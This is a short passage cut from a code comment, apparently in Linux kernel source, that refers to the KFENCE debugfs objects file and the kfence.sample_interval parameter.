 * with /sys/kernel/debug/kfence/objects and the kfence.sample_interval param.
 */
